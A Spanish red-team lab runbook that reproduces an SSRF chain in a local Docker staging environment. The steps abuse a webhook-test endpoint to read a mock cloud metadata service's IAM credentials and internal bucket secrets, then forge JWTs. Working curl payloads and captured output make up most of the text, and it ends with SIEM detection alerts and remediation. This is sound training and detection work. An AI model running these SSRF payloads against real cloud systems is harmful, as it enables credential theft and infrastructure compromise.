# Runbook técnico reproducible — Vulnerabilidad crítica
## Cadena SSRF → robo de credenciales IAM → secretos del bucket (FINV-001 + FINV-006)

> **Objetivo de la rúbrica:** "Reproducir al menos una vulnerabilidad crítica
> mediante un runbook técnico, con evidencia." Este procedimiento es
> determinista y se ejecuta **en vivo** en el entorno autorizado
> `finvia-staging.internal`. Impacto de negocio: **crítico** (compromiso de la
> infraestructura de nube del entorno de staging).

- **Hallazgos:** FINV-001 (SSRF, CVSS 8.5) encadenado con FINV-006 (bucket público, 7.5)
- **MITRE ATT&CK:** T1190 → **T1552.005** (Cloud Instance Metadata API) → **T1530** (Data from Cloud Storage) → T1552.001 (Credentials in Files)
- **Detección esperada (Fase 2):** reglas `R-SSRF-001` (alta/crítica) y `R-S3-001` (media)

---

### 0. Requisitos previos
```bash
# Levantar el entorno autorizado
cd entorno
docker compose up --build -d
docker compose ps        # app-pagos, mock-metadata, mock-s3, siem "Up"
```
En otra terminal, dejar el SIEM observando en vivo (Equipo Azul):
```bash
docker compose logs -f siem
```

### 1. Obtener una sesión de cliente de bajo privilegio
No se requieren privilegios especiales: basta una cuenta de cliente normal.
```bash
TOKEN=$(curl -s -X POST http://localhost:8080/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"ana.torres@cliente.finvia.mx","password":"Primavera2024"}' \
  | python -c "import sys,json;print(json.load(sys.stdin)['token'])")
echo "$TOKEN"
```

### 2. SSRF → listar roles IAM del servicio de metadatos (T1552.005)
La función "probar webhook" consulta la URL del lado del servidor, de modo que
alcanza `metadata.finvia.internal`, inaccesible desde fuera.
```bash
curl -s -X POST http://localhost:8080/api/webhooks/probar \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"url":"http://metadata.finvia.internal/latest/meta-data/iam/security-credentials/"}'
```
**Salida observada:** `{"status_code": 200, "cuerpo": "finvia-staging-role"}`

### 3. SSRF → robar las credenciales IAM temporales (impacto crítico)
```bash
curl -s -X POST http://localhost:8080/api/webhooks/probar \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"url":"http://metadata.finvia.internal/latest/meta-data/iam/security-credentials/finvia-staging-role"}'
```
**Evidencia real capturada** (`evidencias/*_ssrf_FINV-001.json`):
```json
{
  "Code": "Success",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIA5STAGINGFINVIA00",
  "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYLABEXAMPLEKEY",
  "Token": "FwoGZXIvYXdzE...FICTICIO-STAGING-TOKEN...==",
  "Expiration": "2026-12-09T12:33:00Z"
}
```

### 4. SSRF → leer el bucket interno y sus secretos (T1530 + FINV-006)
```bash
curl -s -X POST http://localhost:8080/api/webhooks/probar \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"url":"http://mock-s3:9000/finvia-staging-assets/config/app.env"}'
```
**Evidencia real capturada:**
```
DB_PASSWORD=stg_Finvia_2026
JWT_SECRET=finvia
STRIPE_TEST_KEY=sk_test_FICTICIO
```

### 5. Post-explotación — impacto encadenado
Con `JWT_SECRET=finvia` obtenido del bucket, el atacante puede **firmar tokens
válidos** (FINV-004a) para cualquier usuario/rol, consolidando el compromiso sin
necesidad siquiera de `alg=none`. Esto demuestra el salto de "cliente" a
"control del entorno".

### 6. Verificación de la detección (cierre rojo↔azul)
En la terminal del SIEM deben aparecer, en tiempo real:
```
[ALERTA/ALTA    ] R-SSRF-001  SSRF hacia destino interno (metadata.finvia.internal)
[ALERTA/CRITICA ] R-SSRF-001  Exfiltracion de credenciales IAM via IMDS (SSRF confirmado)
[ALERTA/ALTA    ] R-SSRF-001  SSRF hacia destino interno (mock-s3)
[ALERTA/MEDIA   ] R-S3-001    Listado anonimo del bucket finvia-staging-assets
```
Procesado en lote (para el reporte):
```bash
docker compose run --rm siem python detector.py --once
```

### 7. Contención inmediata (si fuera real)
1. Revocar/rotar las credenciales IAM y los secretos del bucket expuestos.
2. Bloquear egress de la app hacia IMDS y hacia el bucket; activar IMDSv2.
3. Desplegar la lista blanca de URLs del webhook (remediación FINV-001).

> **Limpieza:** `docker compose down -v` elimina contenedores y volúmenes del laboratorio.
